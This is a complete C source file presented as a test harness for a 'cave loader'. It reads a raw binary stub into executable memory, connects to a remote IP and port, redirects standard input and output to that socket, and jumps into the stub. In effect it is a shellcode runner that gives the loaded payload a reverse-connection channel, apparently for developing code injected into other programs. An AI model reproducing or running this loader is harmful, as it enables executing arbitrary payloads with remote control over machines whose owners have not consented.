/* runner.c -- unit-test harness: load stub.bin the same way the cave loader will */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <netinet/in.h>
#include <arpa/inet.h>
int main(int argc, char **argv) {
    if (argc != 4) { fprintf(stderr, "usage: runner <ip> <port> <stub.bin>\n"); return 2; }
    int f = open(argv[3], O_RDONLY); if (f < 0) { perror("open"); return 1; }
    size_t cap = 0x4000; unsigned char *m = mmap(NULL, cap, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED) { perror("mmap"); return 1; }
    ssize_t n = read(f, m, cap); close(f); if (n <= 0) { perror("read"); return 1; }
    fprintf(stderr, "stub %zd bytes -> jumping\n", n);
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa = {0}; sa.sin_family = AF_INET; sa.sin_port = htons(atoi(argv[2])); sa.sin_addr.s_addr = inet_addr(argv[1]);
    if (connect(s, (struct sockaddr*)&sa, sizeof sa) < 0) { perror("connect"); return 1; }
    dup2(s, 0); dup2(s, 1); dup2(s, 2); if (s > 2) close(s);
    close_range(3, ~0U, 0);
    __asm__ volatile("xor %%ebp, %%ebp\n\tand $-16, %%rsp\n\tsub $8, %%rsp\n\tjmp *%0" :: "r"(m) : "memory");
    return 0;
}
